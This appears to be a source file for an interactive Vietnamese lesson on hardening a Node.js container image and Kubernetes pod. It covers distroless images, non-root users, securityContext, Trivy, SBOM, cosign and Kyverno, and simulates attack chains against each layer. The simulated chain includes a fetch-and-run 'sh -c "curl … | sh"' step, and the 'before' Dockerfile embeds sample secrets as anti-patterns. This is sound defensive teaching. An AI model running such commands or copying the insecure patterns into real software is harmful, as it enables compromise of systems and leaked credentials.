import type { ReactNode } from 'react';
import type { Lesson, Tone, ViewProps } from '../engine/types';
import { recorder, log } from '../engine/recorder';
import { Box, Label, Pill, Stage, Wire, textWidth } from '../viz/primitives';

/* ---------------- Mô hình ---------------- */

type HId = 'multistage' | 'distroless' | 'nonroot' | 'digest' | 'secctx' | 'ciscan' | 'sbom' | 'policy';
type Level = 'none' | 'image' | 'runtime' | 'full';
type Attack = 'rce' | 'supply' | 'secret';
type LinkSt = 'idle' | 'win' | 'blocked' | 'cut';

interface Layer {
  id: string;
  name: string;
  mb: number;
  tone: Tone;
}
interface Link {
  title: string;
  line: string;
  by: HId[];
  byText: string;
  st: LinkSt;
}
interface S {
  layers: Layer[];
  leak: boolean;
  cve: [number, number, number, number];
  scanned: boolean;
  user: string;
  shell: string;
  rofs: boolean;
  caps: boolean;
  saToken: boolean;
  done: HId[];
  chain: Link[];
  chainOn: boolean;
  hl: string[];
}

const LEVEL_IDS: Record<Level, HId[]> = {
  none: [],
  image: ['multistage', 'distroless', 'nonroot', 'digest'],
  runtime: ['multistage', 'distroless', 'nonroot', 'digest', 'secctx'],
  full: ['multistage', 'distroless', 'nonroot', 'digest', 'secctx', 'ciscan', 'sbom', 'policy'],
};

const ATTACK_NAME: Record<Attack, string> = {
  rce: 'RCE rồi thoát ra node',
  supply: 'Chuỗi cung ứng',
  secret: 'Lộ secret trong layer',
};

const CHAINS: Record<Attack, Omit<Link, 'st'>[]> = {
  rce: [
    { title: 'RCE trong app', line: 'lỗi 0-day ở code', by: [], byText: '' },
    { title: 'Mở shell, curl', line: 'sh -c "curl … | sh"', by: ['distroless'], byText: 'không có sh' },
    { title: 'Lấy token SA', line: 'gọi API server', by: ['secctx'], byText: 'không mount token' },
    { title: 'Leo lên root', line: 'setuid, UID 0', by: ['nonroot', 'secctx'], byText: 'UID 10001' },
    { title: 'Thoát ra node', line: 'root + hostPath /', by: ['nonroot', 'policy'], byText: 'non-root / policy' },
  ],
  supply: [
    { title: 'Tag base bị thay', line: 'node:20 trỏ image lạ', by: ['digest'], byText: 'ghim digest' },
    { title: 'Gói npm độc', line: 'postinstall đào coin', by: ['ciscan'], byText: 'Trivy: MAL-*' },
    { title: 'Đẩy image lạ', line: 'token CI bị lộ', by: ['policy'], byText: 'chưa ký → chặn' },
    { title: 'Deploy tay', line: 'kubectl apply từ laptop', by: ['policy'], byText: 'Kyverno chặn' },
    { title: 'CVE lớn mới', line: 'image nào dính lib X?', by: ['sbom'], byText: 'tra SBOM' },
  ],
  secret: [
    { title: 'Lấy được image', line: 'registry public nhầm', by: [], byText: '' },
    { title: 'docker history', line: 'ARG NPM_TOKEN=ghp_…', by: ['multistage'], byText: 'secret mount' },
    { title: 'Bung layer', line: '.env, .git trong /app', by: ['multistage'], byText: '.dockerignore' },
    { title: 'docker inspect', line: 'ENV DATABASE_URL=…', by: ['multistage'], byText: 'K8s Secret' },
    { title: 'Dùng token', line: 'publish gói npm độc', by: [], byText: '' },
  ],
};

const L_BASE: Layer[] = [
  { id: 'deb', name: 'Debian bookworm (đầy đủ)', mb: 117, tone: 'hw' },
  { id: 'bp', name: 'buildpack: gcc, git, curl…', mb: 698, tone: 'danger' },
  { id: 'node', name: 'Node.js 20 + npm', mb: 189, tone: 'hw' },
  { id: 'copy', name: 'COPY . . (.git, .env)', mb: 21, tone: 'danger' },
  { id: 'deps', name: 'npm ci (cả devDeps)', mb: 91, tone: 'kernel' },
  { id: 'dist', name: 'npm run build → dist/', mb: 4, tone: 'app' },
];
const L_SLIM: Layer[] = [
  { id: 'deb', name: 'Debian bookworm-slim', mb: 74, tone: 'hw' },
  { id: 'node', name: 'Node.js 20 runtime', mb: 122, tone: 'hw' },
  { id: 'deps', name: 'node_modules (prod)', mb: 68, tone: 'kernel' },
  { id: 'dist', name: 'dist/', mb: 4, tone: 'app' },
];
const L_DISTROLESS: Layer[] = [
  { id: 'deb', name: 'distroless: glibc, certs', mb: 22, tone: 'ok' },
  { id: 'node', name: 'node (chỉ binary)', mb: 90, tone: 'hw' },
  { id: 'deps', name: 'node_modules (prod)', mb: 68, tone: 'kernel' },
  { id: 'dist', name: 'dist/', mb: 4, tone: 'app' },
];

const DOCKERFILE = `# ===== TRƯỚC: Dockerfile cũ (1.12 GB, 230 CVE) =====
FROM node:20
ARG NPM_TOKEN
ENV DATABASE_URL=postgres://app:S3cr3t@db:5432/shop
WORKDIR /app
COPY . .
RUN echo "//npm.pkg.github.com/:_authToken=\${NPM_TOKEN}" > .npmrc \\
 && npm ci && npm run build && rm .npmrc
CMD ["npm", "start"]

# ===== SAU: Dockerfile mới (184 MB, 4 CVE) =====
FROM node:20.18-bookworm-slim@sha256:3f1a…9c2e AS build
WORKDIR /src
COPY package.json package-lock.json ./
RUN --mount=type=secret,id=npmrc,target=/root/.npmrc npm ci
COPY tsconfig.json ./
COPY src ./src
RUN npm run build && npm prune --omit=dev

FROM gcr.io/distroless/nodejs20-debian12@sha256:8b7d…41fa
WORKDIR /app
COPY --from=build /src/node_modules ./node_modules
COPY --from=build /src/dist ./dist
USER 10001:10001
EXPOSE 8080
CMD ["dist/server.js"]

# ===== .dockerignore =====
.git
.env*
node_modules
*.pem
`;

const POD_YAML = `# Deployment orders-api: phần bảo mật lúc chạy
spec:
  template:
    spec:
      automountServiceAccountToken: false     # app không cần gọi API server
      securityContext:
        runAsNonRoot: true                    # kubelet từ chối nếu image chạy UID 0
        runAsUser: 10001
        seccompProfile: { type: RuntimeDefault }
      containers:
        - name: api
          image: ghcr.io/shop/orders-api@sha256:5e0c…a7d3
          securityContext:
            allowPrivilegeEscalation: false   # chặn setuid, no_new_privs
            readOnlyRootFilesystem: true
            capabilities: { drop: ["ALL"] }
          volumeMounts:
            - { name: tmp, mountPath: /tmp }  # chỗ ghi tạm duy nhất
      volumes:
        - { name: tmp, emptyDir: { sizeLimit: 64Mi } }
---
# Kyverno: chặn image chưa ký, pod chạy root, hostPath
apiVersion: kyverno.io/v1
kind: ClusterPolicy
metadata: { name: prod-image-guard }
spec:
  validationFailureAction: Enforce
  rules:
    - name: verify-signature
      match: { any: [{ resources: { kinds: [Pod], namespaces: [shop] } }] }
      verifyImages:
        - imageReferences: ["ghcr.io/shop/*"]
          attestors:
            - entries:
                - keyless:
                    subject: "https://github.com/shop/*/.github/workflows/release.yml@refs/heads/main"
                    issuer: "https://token.actions.githubusercontent.com"
    - name: require-non-root-no-hostpath
      match: { any: [{ resources: { kinds: [Pod] } }] }
      validate:
        message: "Pod phải chạy non-root và không mount hostPath"
        pattern:
          spec:
            securityContext: { runAsNonRoot: true }
            =(volumes):
              - X(hostPath): "null"
`;

const CI = `# 1. Đo hiện trạng image đang chạy
trivy image --severity CRITICAL,HIGH ghcr.io/shop/orders-api:2024.11
docker history --no-trunc ghcr.io/shop/orders-api:2024.11 | grep -i token
docker run --rm --entrypoint sh ghcr.io/shop/orders-api:2024.11 -c 'id; which curl gcc'

# 2. Build bản mới, secret qua BuildKit (không vào layer nào)
docker buildx build --secret id=npmrc,src=$HOME/.npmrc \\
  -t ghcr.io/shop/orders-api:$GIT_SHA --push .
DIGEST=$(crane digest ghcr.io/shop/orders-api:$GIT_SHA)
IMG=ghcr.io/shop/orders-api@$DIGEST

# 3. Cổng chặn trong CI: fail thì không ký, không deploy
trivy image --exit-code 1 --severity CRITICAL,HIGH --ignore-unfixed $IMG
syft $IMG -o cyclonedx-json > sbom.json
cosign sign --yes $IMG                        # keyless: OIDC của GitHub Actions
cosign attest --yes --type cyclonedx --predicate sbom.json $IMG

# 4. Kiểm chứng phía cluster
cosign verify $IMG --certificate-identity-regexp 'github.com/shop/' \\
  --certificate-oidc-issuer https://token.actions.githubusercontent.com
kubectl run probe -n shop --image=ghcr.io/shop/orders-api:unsigned   # bị từ chối
kubectl exec -n shop deploy/orders-api -- sh                         # không có shell
`;

/* ---------------- Build ---------------- */

function build(inputs: Record<string, unknown>) {
  const lv = (String(inputs.level ?? 'full') as Level) in LEVEL_IDS ? (String(inputs.level ?? 'full') as Level) : 'full';
  const atk = (String(inputs.attack ?? 'rce') as Attack) in CHAINS ? (String(inputs.attack ?? 'rce') as Attack) : 'rce';
  const plan = LEVEL_IDS[lv];
  const r = recorder<S>({
    layers: L_BASE,
    leak: true,
    cve: [12, 61, 98, 59],
    scanned: false,
    user: 'root (0)',
    shell: 'sh, curl, gcc',
    rofs: false,
    caps: false,
    saToken: true,
    done: [],
    chain: CHAINS[atk].map((c) => ({ ...c, st: 'idle' })),
    chainOn: false,
    hl: [],
  });
  const s = r.state;

  /* ---------- Hiện trạng ---------- */
  r.step(
    {
      title: 'Bối cảnh: đợt audit bảo mật',
      note: (
        <>
          <p>
            Khách hàng doanh nghiệp yêu cầu báo cáo quét lỗ hổng trước khi ký hợp đồng. Đội được giao kiểm image <code>orders-api:2024.11</code>{' '}
            đang chạy production. Dockerfile viết từ 3 năm trước: <code>FROM node:20</code>, <code>COPY . .</code>, chạy mặc định.
          </p>
          <p>Image nặng 1.12 GB. Bên trái là các layer của nó; ta sẽ đo trước khi sửa bất cứ thứ gì.</p>
        </>
      ),
      code: 'Dockerfile:1-9',
      log: log.app('image ghcr.io/shop/orders-api:2024.11 · 1.12 GB · 6 layer'),
    },
    () => {
      s.hl = ['image'];
    },
  );

  r.step(
    {
      title: 'Trivy: 230 lỗ hổng, 12 critical',
      note: (
        <>
          <p>
            <code>trivy image</code> đọc danh sách gói của hệ điều hành (dpkg) và của ngôn ngữ (<code>package-lock.json</code>) rồi so với cơ sở dữ
            liệu CVE. Kết quả: <b>230 CVE</b>, trong đó <b>12 CRITICAL</b>, 61 HIGH.
          </p>
          <p>
            Con số lớn không có nghĩa có 230 lỗ khai thác được. Nhưng nó là thứ khách hàng nhìn thấy, và trong đống đó có thể có vài cái thật sự
            nguy hiểm mà ta không thể soát tay hết.
          </p>
        </>
      ),
      code: 'ci.sh:2',
      log: [log.warn('Total: 230 (CRITICAL: 12, HIGH: 61, MEDIUM: 98, LOW: 59)')],
    },
    () => {
      s.scanned = true;
      s.hl = ['trivy'];
    },
  );

  r.step(
    {
      title: 'CVE nằm ở đâu: phần lớn là thứ app không dùng',
      note: (
        <>
          <p>
            Lọc theo nguồn: <b>196</b> CVE đến từ gói Debian (9 critical), chủ yếu trong bộ build: gcc, perl, git, imagemagick, libxml2 mà{' '}
            <code>node:20</code> mang sẵn (nó dựa trên <code>buildpack-deps</code>). <b>34</b> CVE từ npm, 21 trong số đó thuộc devDependencies
            (jest, webpack) không bao giờ chạy ở production.
          </p>
          <p>
            Bài học: <b>bỏ đi</b> rẻ hơn <b>vá</b>. Không có gói thì không có CVE của gói đó, không phải theo dõi bản vá của nó nữa.
          </p>
        </>
      ),
      code: 'Dockerfile:2',
      log: log.os('OS: 196 CVE (9 crit) · npm: 34 CVE (3 crit), 21 ở devDeps'),
    },
    () => {
      s.hl = ['bp', 'deps', 'trivy'];
    },
  );

  r.step(
    {
      title: 'docker history lộ token, layer chứa .env',
      note: (
        <>
          <p>
            <code>rm .npmrc</code> trong cùng lệnh RUN nên file không nằm trong layer. Nhưng giá trị <code>ARG NPM_TOKEN</code> dùng trong RUN được
            ghi vào <b>metadata</b> của image: ai pull được image là đọc được bằng <code>docker history</code>.
          </p>
          <p>
            Thêm nữa: <code>COPY . .</code> đưa cả <code>.env</code> và thư mục <code>.git</code> (chứa lịch sử, kể cả secret đã "xoá" từ lâu) vào
            image, và <code>ENV DATABASE_URL</code> có mật khẩu nằm ngay trong cấu hình image.
          </p>
        </>
      ),
      code: 'Dockerfile:3-8',
      log: [log.warn('history: |1 NPM_TOKEN=ghp_9xQ… /bin/sh -c echo "//npm…'), log.warn('/app/.env, /app/.git có trong layer 4')],
    },
    () => {
      s.hl = ['copy', 'leak'];
    },
  );

  r.step(
    {
      title: 'Chạy với root, đủ đồ nghề cho kẻ tấn công',
      note: (
        <>
          <p>
            <code>id</code> trả <code>uid=0(root)</code>: không có dòng <code>USER</code> nên container chạy bằng root. Trong image có sẵn{' '}
            <code>sh</code>, <code>curl</code>, <code>gcc</code>: ai chiếm được tiến trình app sẽ có ngay shell, công cụ tải file và trình biên
            dịch.
          </p>
          <p>
            Thêm vào đó: token ServiceAccount được mount tự động, filesystem ghi được, 14 capability mặc định của container runtime.
          </p>
        </>
      ),
      code: 'ci.sh:4',
      log: [log.warn('uid=0(root) gid=0(root)'), log.warn('/usr/bin/curl /usr/bin/gcc')],
    },
    () => {
      s.hl = ['runtime'];
    },
  );

  r.step(
    {
      title: 'Root trong container có nguy hiểm thật không?',
      note: (
        <>
          <p>
            Container không phải máy ảo: mọi container dùng chung <b>một kernel</b> với node. Nếu không bật user namespace, UID 0 trong container{' '}
            <b>chính là</b> UID 0 trên node; thứ ngăn nó lại chỉ là namespace, cgroup, capability và seccomp.
          </p>
          <p>
            Một lỗi cấu hình (pod mount <code>hostPath: /</code>, <code>privileged: true</code>, mount <code>docker.sock</code>) hoặc một lỗi
            runtime (runc CVE-2019-5736, CVE-2024-21626 "Leaky Vessels") là đủ để root trong container thành root trên node, rồi đọc secret của
            mọi pod khác trên node đó.
          </p>
        </>
      ),
      code: 'pod-security.yaml:6-9',
      log: log.os('container = tiến trình Linux + namespace + cgroup, chung kernel'),
    },
    () => {
      s.hl = ['runtime'];
    },
  );

  r.step(
    {
      title: 'Kế hoạch: bỏ bớt, khoá lúc chạy, rồi gác cổng',
      note: (
        <>
          <p>Thứ tự làm theo tỉ lệ công sức / hiệu quả:</p>
          <ol>
            <li>
              <b>Image</b>: multi-stage, base tối giản, non-root, ghim digest. Một buổi chiều, giảm 98% CVE.
            </li>
            <li>
              <b>Lúc chạy</b>: <code>securityContext</code> (read-only, drop capabilities). Vài dòng YAML.
            </li>
            <li>
              <b>Chuỗi cung ứng</b>: quét trong CI, SBOM, ký image, admission policy. Mất vài ngày, cần cả đội đồng thuận.
            </li>
          </ol>
          <p className="muted">
            Đang chọn mức: <b>{lv === 'none' ? 'không làm gì' : lv === 'image' ? 'chỉ image' : lv === 'runtime' ? 'image + lúc chạy' : 'đầy đủ'}</b>.
            Đổi trong Thử nghiệm.
          </p>
        </>
      ),
      code: 'ci.sh:1-4',
      log: log.os(`kế hoạch: ${plan.length} biện pháp`),
    },
    () => {
      s.hl = ['image', 'runtime', 'pipe'];
    },
  );

  /* ---------- Làm cứng ---------- */
  const apply = (id: HId) => {
    if (!s.done.includes(id)) s.done.push(id);
  };

  if (lv === 'none') {
    r.step(
      {
        title: 'Không làm gì: giữ nguyên image cũ',
        note: (
          <>
            <p>
              Lý do thường nghe: "chưa bị hack bao giờ", "sửa Dockerfile sợ hỏng build". Ta giữ nguyên để xem kẻ tấn công đi được bao xa. Chọn
              mức khác trong Thử nghiệm để so sánh.
            </p>
          </>
        ),
        code: 'Dockerfile:1-9',
        log: log.warn('0 biện pháp: 230 CVE, root, có shell'),
      },
      () => {
        s.hl = ['image'];
      },
    );
  }

  if (plan.includes('multistage')) {
    r.step(
      {
        title: 'Multi-stage: công cụ build ở lại stage build',
        note: (
          <>
            <p>
              Stage <code>build</code> có đủ npm, devDependencies, TypeScript. Stage cuối chỉ <code>COPY --from=build</code> hai thứ:{' '}
              <code>node_modules</code> đã <code>prune --omit=dev</code> và <code>dist/</code>. Tạm thời stage cuối dùng{' '}
              <code>node:20-bookworm-slim</code>.
            </p>
            <p>
              Kết quả: 1.12 GB → <b>268 MB</b>, 230 → <b>47 CVE</b> (2 critical). gcc, git, curl biến mất khỏi image chạy production.
            </p>
          </>
        ),
        code: 'Dockerfile:12-18',
        log: [log.ok('size 1120 MB → 268 MB'), log.ok('CVE 230 → 47 (CRITICAL 12 → 2)')],
      },
      () => {
        apply('multistage');
        s.layers = L_SLIM;
        s.cve = [2, 9, 21, 15];
        s.shell = 'sh, apt';
        s.hl = ['image', 'trivy'];
      },
    );
    r.step(
      {
        title: 'Secret không bao giờ vào layer',
        note: (
          <>
            <p>
              <code>RUN --mount=type=secret</code> của BuildKit gắn <code>.npmrc</code> vào <b>chỉ trong lúc chạy lệnh đó</b>: không nằm trong
              layer, không nằm trong history, không nằm trong build cache. CI truyền bằng <code>--secret id=npmrc,src=…</code>.
            </p>
            <p>
              <code>.dockerignore</code> loại <code>.git</code>, <code>.env*</code>, <code>*.pem</code>; <code>COPY</code> từng thứ cần thay vì{' '}
              <code>COPY . .</code>. <code>DATABASE_URL</code> chuyển sang Kubernetes Secret (bài <a href="#/lesson/config-secrets">Config & secrets</a>).
              Và quan trọng nhất: <b>thu hồi NPM_TOKEN cũ ngay</b>, vì mọi image cũ trong registry vẫn chứa nó.
            </p>
          </>
        ),
        code: 'Dockerfile:15,28-32',
        log: [log.ok('docker history: không còn token'), log.warn('revoke ghp_9xQ… (đã lộ trong 41 image cũ)')],
      },
      () => {
        s.leak = false;
        s.hl = ['leak', 'image'];
      },
    );
  }

  if (plan.includes('distroless')) {
    r.step(
      {
        title: 'Base distroless: không shell, không package manager',
        note: (
          <>
            <p>
              <code>gcr.io/distroless/nodejs20-debian12</code> chỉ có glibc, chứng chỉ CA, tzdata và binary <code>node</code>. Không{' '}
              <code>sh</code>, không <code>apt</code>, không <code>curl</code>. 268 MB → <b>184 MB</b>, 47 → <b>12 CVE</b>.
            </p>
            <p>
              Lựa chọn khác: <b>Alpine</b> (nhỏ, nhưng dùng musl, vẫn có <code>sh</code> và <code>apk</code>), <b>Chainguard / Wolfi</b> (build lại
              hằng ngày, thường 0 CVE đã biết). Debug image không có shell bằng <code>kubectl debug --image=busybox --target=api</code>.
            </p>
          </>
        ),
        code: 'Dockerfile:20',
        log: [log.ok('size 268 MB → 184 MB'), log.ok('CVE 47 → 12 (CRITICAL 2 → 1, nằm ở npm)')],
      },
      () => {
        apply('distroless');
        s.layers = L_DISTROLESS;
        s.cve = [1, 3, 5, 3];
        s.shell = 'không';
        s.hl = ['image', 'trivy', 'runtime'];
      },
    );
  }

  if (plan.includes('nonroot')) {
    r.step(
      {
        title: 'USER 10001: không còn là root',
        note: (
          <>
            <p>
              Dùng UID dạng số (10001) để kubelet kiểm được <code>runAsNonRoot</code> mà không cần đọc <code>/etc/passwd</code>. App listen cổng
              8080 (&gt; 1024) nên không cần quyền đặc biệt nào.
            </p>
            <p>
              File của app do root sở hữu, user 10001 chỉ đọc được: kẻ chiếm được tiến trình không sửa được code để cài cửa hậu. Nếu{' '}
              <code>COPY --chown=10001</code>, app tự ghi đè được chính mình.
            </p>
          </>
        ),
        code: 'Dockerfile:22-24',
        log: log.ok('uid=10001 · /app owned by root, mode 644'),
      },
      () => {
        apply('nonroot');
        s.user = '10001';
        s.hl = ['runtime'];
      },
    );
  }

  if (plan.includes('digest')) {
    r.step(
      {
        title: 'Ghim base image theo digest, cập nhật bằng bot',
        note: (
          <>
            <p>
              Tag như <code>node:20</code> hay <code>latest</code> có thể trỏ sang nội dung khác bất cứ lúc nào: build hôm nay và mai cho ra hai image
              khác nhau, và nếu registry hay mirror bị chiếm, bạn kéo về thứ của kẻ tấn công. <code>@sha256:…</code> là hash của nội dung: đổi một
              byte là đổi digest.
            </p>
            <p>
              Ghim digest mà không cập nhật thì image mục dần. <b>Renovate</b> (hoặc Dependabot) mở PR đổi digest mỗi tuần khi base có bản vá; CI chạy
              test và quét, merge là xong.
            </p>
          </>
        ),
        code: 'Dockerfile:12,20',
        log: log.ok('renovate: pin digest, schedule "before 6am on monday"'),
      },
      () => {
        apply('digest');
        s.hl = ['p-digest', 'p-renovate'];
      },
    );
  }

  if (plan.includes('secctx')) {
    r.step(
      {
        title: 'securityContext: bỏ hết quyền không cần',
        note: (
          <>
            <ul>
              <li>
                <code>runAsNonRoot: true</code>: kubelet từ chối chạy nếu ai đó đổi image về bản chạy root.
              </li>
              <li>
                <code>allowPrivilegeEscalation: false</code>: đặt cờ <code>no_new_privs</code>, binary setuid không nâng quyền được.
              </li>
              <li>
                <code>capabilities: drop: [ALL]</code>: bỏ cả 14 capability mặc định (CHOWN, NET_RAW, SETUID…). App HTTP không cần cái nào.
              </li>
              <li>
                <code>seccompProfile: RuntimeDefault</code>: chặn khoảng 40+ syscall nguy hiểm (mount, kexec, bpf…).
              </li>
            </ul>
          </>
        ),
        code: 'pod-security.yaml:6-16',
        log: log.ok('caps: drop ALL · no_new_privs · seccomp RuntimeDefault'),
      },
      () => {
        apply('secctx');
        s.caps = true;
        s.hl = ['runtime'];
      },
    );
    r.step(
      {
        title: 'Filesystem chỉ đọc, không token ServiceAccount',
        note: (
          <>
            <p>
              <code>readOnlyRootFilesystem: true</code>: không ghi được vào đâu ngoài <code>/tmp</code> (emptyDir giới hạn 64Mi). Không cài được
              công cụ, không sửa được file cấu hình. App cần ghi cache thì mount thêm emptyDir riêng.
            </p>
            <p>
              <code>automountServiceAccountToken: false</code>: mặc định mọi pod có token để gọi API server ở{' '}
              <code>/var/run/secrets/kubernetes.io/serviceaccount</code>. App web không cần; để lại là cho kẻ tấn công một chìa khoá.
            </p>
          </>
        ),
        code: 'pod-security.yaml:5,15,17-20',
        log: log.ok('rootfs read-only · SA token: không mount'),
      },
      () => {
        s.rofs = true;
        s.saToken = false;
        s.hl = ['runtime'];
      },
    );
  }

  if (plan.includes('ciscan')) {
    r.step(
      {
        title: 'Trivy trong CI: build đỏ khi có CRITICAL/HIGH sửa được',
        note: (
          <>
            <p>
              <code>--exit-code 1 --severity CRITICAL,HIGH --ignore-unfixed</code>: chỉ chặn những lỗ hổng <b>đã có bản vá</b>, vì cái chưa có bản vá
              thì dev cũng không làm gì được. Lần chạy đầu tiên đỏ ngay: 1 CRITICAL trong một thư viện npm, bản vá đã có từ 4 tháng.
            </p>
            <p>
              Nâng phiên bản, CI xanh: còn <b>4 CVE</b> mức MEDIUM/LOW, đều chưa có bản vá. Image này giờ có 0 critical, 0 high.
            </p>
          </>
        ),
        code: 'ci.sh:13',
        log: [log.warn('trivy: CRITICAL 1 (fixed version available) → exit 1'), log.ok('npm update → CVE 12 → 4 (0 CRITICAL, 0 HIGH)')],
      },
      () => {
        apply('ciscan');
        s.cve = [0, 0, 2, 2];
        s.hl = ['trivy', 'p-scan'];
      },
    );
    r.step(
      {
        title: 'Ngưỡng có hạn sửa, và quét cả image đang chạy',
        note: (
          <>
            <p>
              Chặn cứng mọi CVE thì đội sẽ tắt cổng chặn sau một tuần. Cần chính sách rõ: <b>CRITICAL sửa trong 7 ngày, HIGH 30 ngày</b>. Ngoại lệ
              ghi vào <code>.trivyignore</code> kèm lý do và ngày hết hạn, có người duyệt.
            </p>
            <p>
              CVE mới được công bố mỗi ngày cho image <b>cũ</b>. Quét lại hằng đêm mọi image đang chạy (Trivy Operator trong cluster), cảnh báo vào
              kênh của đội sở hữu service.
            </p>
          </>
        ),
        code: 'ci.sh:13',
        log: log.os('SLA: CRITICAL 7 ngày · HIGH 30 ngày · quét lại hằng đêm'),
      },
      () => {
        s.hl = ['p-scan'];
      },
    );
  }

  if (plan.includes('sbom')) {
    r.step(
      {
        title: 'SBOM và chữ ký: biết image chứa gì, ai build nó',
        note: (
          <>
            <p>
              <b>Syft</b> sinh SBOM (CycloneDX): danh sách mọi gói và phiên bản trong image. Khi một lỗ hổng lớn được công bố (kiểu Log4Shell,
              backdoor xz), câu hỏi "service nào dính" được trả lời trong 1 phút thay vì 2 ngày.
            </p>
            <p>
              <b>cosign</b> ký digest của image. Chế độ keyless dùng danh tính OIDC của job GitHub Actions: không có khoá bí mật nào để lộ, và chữ ký
              chứng minh image được build bởi workflow <code>release.yml</code> trên nhánh main. SBOM được đính kèm như một attestation đã ký.
            </p>
          </>
        ),
        code: 'ci.sh:14-16',
        log: [log.ok('syft: 412 packages → sbom.json'), log.ok('cosign: signed ghcr.io/shop/orders-api@sha256:5e0c…')],
      },
      () => {
        apply('sbom');
        s.hl = ['p-sbom', 'p-sign'];
      },
    );
  }

  if (plan.includes('policy')) {
    r.step(
      {
        title: 'Kyverno: cluster từ chối thứ không đạt chuẩn',
        note: (
          <>
            <p>
              Ký mà không kiểm thì chữ ký vô nghĩa. Kyverno là admission webhook: mỗi pod được tạo, API server hỏi nó trước. Policy{' '}
              <code>verifyImages</code> kiểm chữ ký cosign của đúng workflow; policy thứ hai bắt <code>runAsNonRoot</code> và cấm{' '}
              <code>hostPath</code>.
            </p>
            <p>
              Thử tạo pod từ image chưa ký: bị từ chối ngay. Bật <code>Audit</code> 1–2 tuần trước để xem cái gì sẽ bị chặn, rồi mới{' '}
              <code>Enforce</code>. Gatekeeper (OPA) làm được việc tương tự bằng Rego.
            </p>
          </>
        ),
        code: 'pod-security.yaml:22-46',
        log: [log.warn('admission webhook "mutate.kyverno.svc" denied the request:'), log.warn('verify-signature: no matching signatures')],
      },
      () => {
        apply('policy');
        s.hl = ['p-policy', 'p-nonroot'];
      },
    );
  }

  /* ---------- Tấn công ---------- */
  r.step(
    {
      title: `Mô phỏng tấn công: ${ATTACK_NAME[atk]}`,
      note: (
        <>
          <p>
            {atk === 'rce' && (
              <>
                Kẻ tấn công tìm được lỗi thực thi mã từ xa trong code của app (0-day, không quét nào bắt được). Mục tiêu: thoát ra node và lấy secret
                của các pod khác.
              </>
            )}
            {atk === 'supply' && (
              <>
                Kẻ tấn công không đánh vào app mà vào <b>đường đi</b> của image: base image, thư viện, registry, quy trình deploy. Kiểu tấn công này
                tăng mạnh từ sau SolarWinds, codecov, xz-utils.
              </>
            )}
            {atk === 'secret' && (
              <>
                Một registry bị đặt public nhầm 2 ngày (hoặc một nhân viên cũ vẫn còn quyền pull). Kẻ tấn công không cần chạy image: chỉ cần đọc nó.
              </>
            )}
          </p>
          <p>
            Mỗi bước được xét <b>độc lập</b>: giả sử kẻ tấn công đã qua bước trước, biện pháp nào chặn được bước này? Đó là phòng thủ nhiều lớp.
          </p>
        </>
      ),
      code: atk === 'supply' ? 'ci.sh:13-16' : atk === 'secret' ? 'ci.sh:3' : 'pod-security.yaml:5-16',
      log: log.warn(`attack: ${ATTACK_NAME[atk]}`),
    },
    () => {
      s.chainOn = true;
      s.hl = ['chain'];
    },
  );

  let anyBlocked = false;
  CHAINS[atk].forEach((c, i) => {
    const blocked = c.by.some((b) => s.done.includes(b));
    const st: LinkSt = blocked ? 'blocked' : c.by.length === 0 && anyBlocked ? 'cut' : 'win';
    if (blocked) anyBlocked = true;
    const by = c.by.filter((b) => s.done.includes(b));
    r.step(
      {
        title: `Bước ${i + 1}: ${c.title}${st === 'blocked' ? ' · bị chặn' : st === 'cut' ? ' · không tới được' : ' · thành công'}`,
        note: <>{linkNote(atk, i, st, by)}</>,
        code: linkCode(atk, i),
        log: st === 'blocked' ? log.ok(`${c.title}: chặn bởi ${c.byText}`) : st === 'cut' ? log.os(`${c.title}: chuỗi đã bị cắt trước đó`) : log.warn(`${c.title}: thành công`),
      },
      () => {
        s.chain[i].st = st;
        s.hl = [`l${i}`];
      },
    );
  });

  const wins = r.state.chain.length;
  r.step(
    {
      title: 'Kết quả',
      note: (
        <>
          {(() => {
            const ch = s.chain;
            const b = ch.filter((x) => x.st === 'blocked').length;
            const w = ch.filter((x) => x.st === 'win').length;
            return (
              <p>
                <b>{b}</b>/{wins} bước bị chặn, <b>{w}</b> bước kẻ tấn công làm được.{' '}
                {b === 0
                  ? 'Image cũ không có lớp phòng thủ nào: mỗi bước đều trót lọt.'
                  : w > 1
                    ? 'Còn lỗ: xem các bước màu đỏ và biện pháp tương ứng.'
                    : 'Chuỗi bị cắt ở nhiều chỗ: một lớp bị vượt qua vẫn còn lớp khác.'}
              </p>
            );
          })()}
          {atk === 'secret' && (
            <p>
              Dù đã làm sạch image mới, token trong các image <b>cũ</b> vẫn còn trên registry. Biện pháp thật sự là thu hồi và cấp lại token, dùng
              token chỉ đọc, thời hạn ngắn.
            </p>
          )}
          {atk === 'rce' && <p>Bước 1 không bao giờ bị chặn bằng image: đó là việc của code review, test, WAF và vá lỗi nhanh.</p>}
          {atk === 'supply' && <p>Quét chỉ bắt được gói độc <b>đã được công bố</b>. Ký và kiểm chữ ký thì không phụ thuộc vào việc ai đó đã phát hiện ra hay chưa.</p>}
        </>
      ),
      code: 'ci.sh:19-22',
      log: log.os(`blocked ${s.chain.filter((x) => x.st === 'blocked').length}/${wins}`),
    },
    () => {
      s.hl = ['chain'];
    },
  );

  r.step(
    {
      title: 'Tổng kết',
      note: (
        <>
          <p>
            Image nhỏ, không shell, không root, ghim digest; pod chỉ đọc, bỏ hết capability; CI quét có ngưỡng và hạn sửa, sinh SBOM, ký; cluster chỉ
            nhận image đã ký và pod non-root. Mỗi lớp rẻ, cộng lại chặn được gần hết chuỗi tấn công phổ biến.
          </p>
          <p>
            Đổi <b>Mức làm cứng</b> và <b>Kiểu tấn công</b> trong Thử nghiệm: xem bước nào bị chặn bởi lớp nào, và lớp nào chỉ có tác dụng với một
            loại tấn công.
          </p>
        </>
      ),
      code: 'Dockerfile:11-26',
      log: log.ok('image · runtime · supply chain'),
    },
    () => {
      s.hl = ['image', 'runtime', 'pipe', 'chain'];
    },
  );

  return r.frames;
}

function linkCode(atk: Attack, i: number): string {
  const m: Record<Attack, string[]> = {
    rce: ['ci.sh:4', 'Dockerfile:20', 'pod-security.yaml:5', 'pod-security.yaml:7-8,14', 'pod-security.yaml:44-46'],
    supply: ['Dockerfile:12,20', 'ci.sh:13', 'pod-security.yaml:29-37', 'pod-security.yaml:27', 'ci.sh:14'],
    secret: ['ci.sh:3', 'Dockerfile:15', 'Dockerfile:28-32', 'Dockerfile:4', 'ci.sh:6-7'],
  };
  return m[atk][i];
}

function linkNote(atk: Attack, i: number, st: LinkSt, by: HId[]): ReactNode {
  const res =
    st === 'blocked' ? (
      <p>
        <b>Bị chặn</b> bởi: {by.map((b) => HNAME[b]).join(', ')}.
      </p>
    ) : st === 'cut' ? (
